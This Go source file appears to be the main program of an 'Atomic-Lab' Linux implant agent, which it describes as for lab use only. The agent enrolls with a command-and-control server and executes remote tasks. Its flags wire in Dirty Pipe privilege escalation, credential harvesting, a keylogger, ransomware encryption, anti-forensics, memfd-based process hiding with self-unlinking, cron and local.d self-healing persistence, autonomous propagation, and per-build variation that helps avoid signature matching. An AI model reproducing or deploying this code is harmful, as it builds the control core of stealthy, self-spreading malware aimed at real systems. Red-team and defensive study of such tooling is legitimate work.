// Command agent is the Atomic-Lab Linux agent. It registers with the C2 over
// TLS using an enrollment token, sends heartbeats, executes tasks and
// reconnects with exponential backoff. For isolated lab use only.
package main

import (
	"context"
	cryptorand "crypto/rand"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"log/slog"
	"os"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"

	"atomic-lab/internal/agent"
	"atomic-lab/internal/autospread"
	"atomic-lab/internal/selfheal"
	"atomic-lab/internal/stealth"
)

// Build-time bootstrap defaults. They can be injected with:
//
//	go build -ldflags "-X main.defaultC2=192.168.56.10:1995 -X main.defaultEnrollID=enr_... -X main.defaultEnrollToken=... -X main.defaultPin=<spki_pin_hex>" ./cmd/agent
//
// so a binary delivered as a bare `nohup <path>` (propagation artifact
// delivery) can register with the C2 without command-line arguments or env.
var (
	defaultC2               string
	defaultEnrollID         string
	defaultEnrollToken      string
	defaultPin              string
	defaultRendezvousFile   string
	defaultRendezvousPubKey string

	// buildTag is a non-functional per-build marker. The evolution variant
	// factory sets it with -X so two generations do not share identical
	// binaries; runtime.KeepAlive below keeps the value in the image.
	buildTag             string
	defaultVersion       string
	defaultAgentIDPrefix string
	defaultAgentID       string
	defaultHeartbeat     string
	defaultLogLevel      string
	// Self-heal build defaults. Empty keeps -watchdog / -selfheal off; a
	// dedicated lab artifact can bake them on with -X main.defaultWatchdog=1
	// -X main.defaultSelfHeal=1 -X main.defaultSelfHealName=atomic-agent.
	defaultWatchdog     string
	defaultSelfHeal     string
	defaultSelfHealName string
)

func randomAgentIDSuffix() string {
	var b [4]byte
	if _, err := cryptorand.Read(b[:]); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b[:])
}

// randomAgentID mirrors the id shape agent.New generates when none is given
// ("agent-" + 16 random bytes hex). Resolving it in main makes the guardian,
// its restarted children and the single-instance lock agree on one identity.
func randomAgentID() string {
	var b [16]byte
	if _, err := cryptorand.Read(b[:]); err != nil {
		return "agent-" + fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return "agent-" + hex.EncodeToString(b[:])
}

func envInt(key string) int {
	n, err := strconv.Atoi(strings.TrimSpace(os.Getenv(key)))
	if err != nil {
		return 0
	}
	return n
}

func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

func envBool(key string) bool {
	v := os.Getenv(key)
	return v == "1" || v == "true" || v == "TRUE" || v == "yes" || v == "YES"
}

func main() {
	runtime.KeepAlive(buildTag)
	versionDefault := agent.Version
	if defaultVersion != "" {
		versionDefault = defaultVersion
	}
	logLevelDefault := "info"
	if defaultLogLevel != "" {
		logLevelDefault = defaultLogLevel
	}
	var heartbeatDefault time.Duration
	if defaultHeartbeat != "" {
		d, err := time.ParseDuration(defaultHeartbeat)
		if err != nil || d < 0 {
			fmt.Fprintln(os.Stderr, "invalid build-time heartbeat default")
			os.Exit(2)
		}
		heartbeatDefault = d
	}
	agentIDDefault := envOr("ATOMIC_AGENT_ID", defaultAgentID)
	if agentIDDefault == "" && defaultAgentIDPrefix != "" {
		agentIDDefault = defaultAgentIDPrefix + randomAgentIDSuffix()
	}
	if agentIDDefault == "" {
		agentIDDefault = randomAgentID()
	}
	c2 := flag.String("c2", envOr("ATOMIC_C2", defaultC2), "C2 agent gateway address host:port (env ATOMIC_C2; build-time defaultC2)")
	enrollID := flag.String("enroll-id", envOr("ATOMIC_ENROLL_ID", defaultEnrollID), "enrollment id enr_... (env ATOMIC_ENROLL_ID; build-time defaultEnrollID)")
	enrollToken := flag.String("enroll-token", envOr("ATOMIC_ENROLL_TOKEN", defaultEnrollToken), "enrollment token secret (env ATOMIC_ENROLL_TOKEN; build-time defaultEnrollToken)")
	pin := flag.String("pin", envOr("ATOMIC_SERVER_PIN", defaultPin), "hex SHA-256 SPKI pin of the C2 TLS certificate (env ATOMIC_SERVER_PIN; build-time defaultPin)")
	agentID := flag.String("agent-id", agentIDDefault, "agent id (default random; build-time defaultAgentIDPrefix adds a random suffix)")
	rendezvousFile := flag.String("rendezvous-file", envOr("ATOMIC_RENDEZVOUS_FILE", defaultRendezvousFile), "path to ed25519-signed C2 endpoint bundle (env ATOMIC_RENDEZVOUS_FILE; enables multi-endpoint failover)")
	rendezvousPub := flag.String("rendezvous-pubkey", envOr("ATOMIC_RENDEZVOUS_PUBKEY", defaultRendezvousPubKey), "hex ed25519 public key verifying the rendezvous bundle (env ATOMIC_RENDEZVOUS_PUBKEY)")
	heartbeat := flag.Duration("heartbeat", heartbeatDefault, "heartbeat interval override (0 = server value; build-time defaultHeartbeat)")
	version := flag.String("version", versionDefault, "agent version string")
	logLevel := flag.String("log-level", logLevelDefault, "debug|info|warn|error")
	enablePrivescRun := flag.Bool("enable-privesc-run", envBool("ATOMIC_ENABLE_PRIVESC_RUN"), "lab-only: enable local_privesc_run (built-in Dirty Pipe harness and external PrivescHarnessDir harnesses); default false")
	privescHarnessDir := flag.String("privesc-harness-dir", envOr("ATOMIC_PRIVESC_HARNESS_DIR", ""), "directory of operator-supplied lab harnesses named <CVE> (env ATOMIC_PRIVESC_HARNESS_DIR)")
	updatePub := flag.String("update-pub", envOr("ATOMIC_UPDATE_PUB", ""), "hex Ed25519 public key for signed update/artifact verification (env ATOMIC_UPDATE_PUB)")
	updateStagingDir := flag.String("update-staging-dir", envOr("ATOMIC_UPDATE_STAGING_DIR", ""), "staging directory for verified update files (env ATOMIC_UPDATE_STAGING_DIR)")
	enablePostExploit := flag.Bool("enable-post-exploit", envBool("ATOMIC_ENABLE_POST_EXPLOIT"), "lab-only: enable post-exploitation tasks: persistence, evasion/anti-forensics, credential harvesting, ransomware simulation, keylogger and stress vectors (env ATOMIC_ENABLE_POST_EXPLOIT=1); default false")
	ransomKeyDir := flag.String("ransom-key-dir", envOr("ATOMIC_RANSOM_KEY_DIR", ""), "directory where ransom_encrypt stores generated RSA private keys for recovery (env ATOMIC_RANSOM_KEY_DIR)")
	postExploitRoots := flag.String("post-exploit-roots", envOr("ATOMIC_POST_EXPLOIT_ROOTS", ""), "comma-separated root directories destructive post-exploit tasks may touch (env ATOMIC_POST_EXPLOIT_ROOTS); default: OS temp directory")
	stealthMode := flag.Bool("stealth", envBool("ATOMIC_STEALTH"), "lab-only Linux userland stealth: re-exec self from memfd, set process name/non-dumpable and scrub argv (env ATOMIC_STEALTH=1); default false; disposable VM only")
	stealthUnlink := flag.Bool("stealth-unlink", envBool("ATOMIC_STEALTH_UNLINK"), "with -stealth: unlink the original disk image only after confirmed memfd re-exec (env ATOMIC_STEALTH_UNLINK=1); destructive, snapshot VM first")
	stealthName := flag.String("stealth-name", envOr("ATOMIC_STEALTH_NAME", stealth.DefaultProcessName), "with -stealth: Linux comm name, max 15 bytes (env ATOMIC_STEALTH_NAME)")
	autospreadConfig := flag.String("autospread-config", envOr("ATOMIC_AUTOSPREAD_CONFIG", ""), "optional JSON config for autonomous local lab propagation (env ATOMIC_AUTOSPREAD_CONFIG); default disabled")
	watchdog := flag.Bool("watchdog", envBool("ATOMIC_WATCHDOG") || defaultWatchdog == "1", "lab-only self-heal guardian: supervise a -child agent process and restart it with backoff after exit/kill (env ATOMIC_WATCHDOG=1; build-time defaultWatchdog); default false")
	selfHeal := flag.Bool("selfheal", envBool("ATOMIC_SELFHEAL") || defaultSelfHeal == "1", "lab-only self-heal: install and periodically repair local.d + crontab launch entries for the watchdog (env ATOMIC_SELFHEAL=1; build-time defaultSelfHeal); default false")
	selfHealName := flag.String("selfheal-name", envOr("ATOMIC_SELFHEAL_NAME", defaultSelfHealName), "self-heal artifact / instance name (default atomic-agent)")
	selfHealRoot := flag.String("selfheal-root", envOr("ATOMIC_SELFHEAL_ROOT", ""), "test-only filesystem prefix for self-heal artifacts (env ATOMIC_SELFHEAL_ROOT); empty = real host paths")
	lockDir := flag.String("lock-dir", envOr("ATOMIC_LOCK_DIR", ""), "directory for the single-instance lock and PID registry (default /run/atomic-lab, fallback tmp; with -selfheal-root: <root>/run/atomic-lab)")
	childFlag := flag.Bool("child", false, "internal: run as the supervised child of the self-heal guardian (set by the guardian; skips lock and watchdog)")
	uninstall := flag.Bool("uninstall", false, "LOCAL ONLY: stop the guardian/agent recorded for -selfheal-name and remove self-heal artifacts, then exit (never available as a C2 task)")
	flag.Parse()

	// The guardian marks its child with both the internal -child flag and the
	// ATOMIC_SELFHEAL_CHILD environment variable. Children never supervise,
	// heal or uninstall; those actions belong to the guardian or the local
	// operator only. Build-time/env defaults for -selfheal are ignored in a
	// child so a watchdog-only guardian cannot accidentally enable healing.
	child := *childFlag || envBool("ATOMIC_SELFHEAL_CHILD")
	if child {
		*watchdog = false
		*selfHeal = envBool("ATOMIC_SELFHEAL_ACTIVE")
		if v, ok := os.LookupEnv("ATOMIC_SELFHEAL_NAME"); ok && v != "" {
			*selfHealName = v
		}
		if v, ok := os.LookupEnv("ATOMIC_SELFHEAL_ROOT"); ok {
			*selfHealRoot = v
		}
	}
	selfHealNameValue := selfheal.SanitizeName(*selfHealName)
	stateDir := selfheal.ResolveStateDir(*lockDir, *selfHealRoot)

	// Local-only removal. There is no C2 task that reaches this branch: the
	// agent task handlers explicitly refuse remote uninstall while self-heal
	// is active (ERR_SELFHEAL_PROTECTED).
	if *uninstall && !child {
		exe, _ := os.Executable()
		rep, uerr := selfheal.UninstallLocal(context.Background(), selfheal.LocalOptions{
			Name: selfHealNameValue, Root: *selfHealRoot, StateDir: stateDir, Binary: exe,
		})
		if uerr != nil {
			fmt.Fprintln(os.Stderr, "agent: local self-heal uninstall failed:", uerr)
			os.Exit(1)
		}
		fmt.Printf("self-heal uninstalled: name=%s stopped_pid=%d registry_removed=%v\n", selfHealNameValue, rep.StoppedPID, rep.RegistryRemoved)
		for _, c := range rep.Changes {
			fmt.Printf("  %-9s %s %s\n", c.Kind, c.Path, c.Detail)
		}
		return
	}

	if *stealthUnlink && !*stealthMode {
		fmt.Fprintln(os.Stderr, "agent: -stealth-unlink requires -stealth")
		os.Exit(2)
	}
	// The guardian never re-execs itself from memfd: only plain agents and
	// supervised children use the stealth runtime. The child's -stealth flag
	// survives argument filtering, so the supervised agent still gets it.
	if *stealthMode && !*watchdog {
		if err := stealth.ReexecIfNeeded(stealth.ReexecOptions{MemfdName: *stealthName}); err != nil {
			// Re-exec failed before touching the original disk image. On
			// non-Linux platforms this is the fail-closed unsupported path.
			fmt.Fprintln(os.Stderr, "agent: stealth re-exec unavailable:", err)
			os.Exit(2)
		}
		// The memfd stage overwrites original argv bytes after agent.New.
		// Detach every string flag so C2/enrollment/pin values do not alias
		// memory that will be scrubbed.
		cloneAgentStringFlags(c2, enrollID, enrollToken, pin, agentID, rendezvousFile, rendezvousPub,
			version, logLevel, privescHarnessDir, updatePub, updateStagingDir, ransomKeyDir, postExploitRoots, stealthName, autospreadConfig,
			selfHealName, selfHealRoot, lockDir)
	}

	level := slog.LevelInfo
	switch *logLevel {
	case "debug":
		level = slog.LevelDebug
	case "warn":
		level = slog.LevelWarn
	case "error":
		level = slog.LevelError
	}
	logger := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: level})).With("component", "agent")
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	if !child {
		exe, exeErr := os.Executable()
		if exeErr != nil {
			logger.Error("cannot determine executable for self-heal", "err", exeErr)
			os.Exit(2)
		}
		// Single-instance lock: always taken by a top-level agent (plain or
		// guardian), keyed by agent-id. A second launcher for the same id exits
		// with code 3 instead of registering a duplicate session. The child of
		// the guardian is the only process that skips it.
		lockKey := selfheal.LockKey(*agentID, selfHealNameValue)
		lk, lockErr := selfheal.AcquireLock(stateDir, lockKey)
		if lockErr != nil {
			if errors.Is(lockErr, selfheal.ErrAlreadyRunning) {
				// Periodic cron/local.d relaunches while the guardian is alive
				// land here: exit quietly with a distinct code so hooks do not
				// spam the log and no second session is registered.
				if fi, statErr := os.Stderr.Stat(); statErr == nil && fi.Mode()&os.ModeCharDevice != 0 {
					fmt.Fprintf(os.Stderr, "agent: another instance for %s is already running; exiting\n", lockKey)
				}
				os.Exit(3)
			}
			logger.Error("cannot acquire single-instance lock", "err", lockErr, "state_dir", stateDir)
			os.Exit(1)
		}
		defer lk.Release()

		if *watchdog {
			logger.Info("self-heal watchdog starting", "name", selfHealNameValue, "selfheal", *selfHeal, "lock", lk.Path(), "state_dir", stateDir)
			rep, gerr := selfheal.Guardian(ctx, selfheal.GuardianConfig{
				Name: selfHealNameValue, Root: *selfHealRoot, StateDir: stateDir, AgentID: *agentID, LockPath: lk.Path(),
				Binary: exe, Args: os.Args[1:], LockDirFlag: *lockDir, SelfHeal: *selfHeal,
				Logger: logger,
			})
			if gerr != nil {
				logger.Error("self-heal watchdog exited with error", "err", gerr)
				os.Exit(1)
			}
			logger.Info("self-heal watchdog stopped", "child_starts", rep.Starts)
			return
		}
		if *selfHeal {
			// Plain -selfheal mode: no supervisor, but install/heal artifacts
			// (which launch the guardian form on the next boot or cron tick)
			// and record our PID so local -uninstall can stop us.
			reg := selfheal.Registry{PID: os.Getpid(), Name: selfHealNameValue, AgentID: *agentID, LockPath: lk.Path(), StartedAt: time.Now().UTC()}
			if err := selfheal.WriteRegistry(stateDir, reg); err != nil {
				logger.Warn("self-heal: cannot write pid registry", "err", err)
			} else {
				defer selfheal.RemoveRegistry(stateDir, selfHealNameValue, os.Getpid())
			}
			opts := selfheal.Options{
				Name: selfHealNameValue, Root: *selfHealRoot, Binary: exe,
				GuardianArgs: selfheal.GuardianArgs(os.Args[1:], selfHealNameValue, *selfHealRoot, *lockDir),
			}
			go selfheal.RunHealer(ctx, opts, selfheal.DefaultHealInterval, logger.With("component", "selfheal"))
		}
	} else if ppid := envInt("ATOMIC_SELFHEAL_PARENT_PID"); ppid > 0 {
		// If the guardian is SIGKILLed, the child is reparented; exit so the
		// next cron/local.d launch starts a single fresh guardian+child pair.
		go selfheal.WatchParent(ppid, 500*time.Millisecond, func() {
			logger.Warn("self-heal guardian exited; supervised child stopping", "guardian_pid", ppid)
			os.Exit(1)
		})
	}

	a, err := agent.New(agent.Config{
		C2Addr: *c2, EnrollID: *enrollID, EnrollToken: *enrollToken, ServerPinSHA256: *pin,
		RendezvousFile: *rendezvousFile, RendezvousPublicKeyHex: *rendezvousPub,
		AgentID: *agentID, Arch: runtime.GOARCH, OS: runtime.GOOS, Version: *version,
		HeartbeatInterval: *heartbeat, Logger: logger,
		EnablePrivescRun: *enablePrivescRun, PrivescHarnessDir: *privescHarnessDir,
		UpdatePublicKeyHex: *updatePub, UpdateStagingDir: *updateStagingDir,
		EnablePostExploit: *enablePostExploit, RansomKeyDir: *ransomKeyDir,
		PostExploitRoots: splitCSV(*postExploitRoots),
		SelfHealActive:   *selfHeal, SelfHealName: selfHealNameValue, SelfHealRoot: *selfHealRoot,
	})
	if err != nil {
		logger.Error("invalid agent config", "err", err)
		os.Exit(2)
	}
	if *stealthMode && stealth.Active() {
		// Harden only after the agent has copied all configuration. An opt-in
		// unlink that is not permitted leaves the original image in place and
		// is reported as a warning; it does not prevent startup.
		if err := stealth.ApplyRuntime(stealth.RuntimeOptions{
			ProcessName:    *stealthName,
			UnlinkOriginal: *stealthUnlink,
		}); err != nil {
			logger.Warn("stealth runtime hardening incomplete", "err", err)
		}
	}
	var spreadRunner *autospread.Runner
	if strings.TrimSpace(*autospreadConfig) != "" {
		spreadCfg, cerr := autospread.LoadConfig(*autospreadConfig)
		if cerr != nil {
			logger.Error("invalid autospread config", "err", cerr)
			os.Exit(2)
		}
		if !spreadCfg.Enabled {
			logger.Info("autospread disabled by config", "config", *autospreadConfig)
		} else {
			var rerr error
			spreadRunner, rerr = autospread.NewRunner(spreadCfg, autospread.Options{
				Logger: logger.With("component", "autospread"),
			})
			if rerr != nil {
				logger.Error("invalid autospread setup", "err", rerr)
				os.Exit(2)
			}
		}
	}
	logger.Info("agent starting", "c2", *c2, "rendezvous_file", *rendezvousFile, "arch", runtime.GOARCH, "version", *version, "heartbeat_override", heartbeat.String(), "post_exploit", *enablePostExploit)
	if spreadRunner != nil {
		logger.Info("autospread starting", "targets", len(spreadRunner.Snapshot()))
		go func() {
			if err := spreadRunner.Run(ctx); err != nil && ctx.Err() == nil {
				logger.Error("autospread stopped", "err", err)
			}
		}()
	}
	if err := a.Run(ctx); err != nil {
		logger.Error("agent exited with error", "err", err)
		os.Exit(1)
	}
	logger.Info("agent stopped")
}

// cloneAgentStringFlags detaches string flag values from original argv memory
// before the stealth stage overwrites that memory in place.
func cloneAgentStringFlags(ptrs ...*string) {
	for _, p := range ptrs {
		*p = strings.Clone(*p)
	}
}
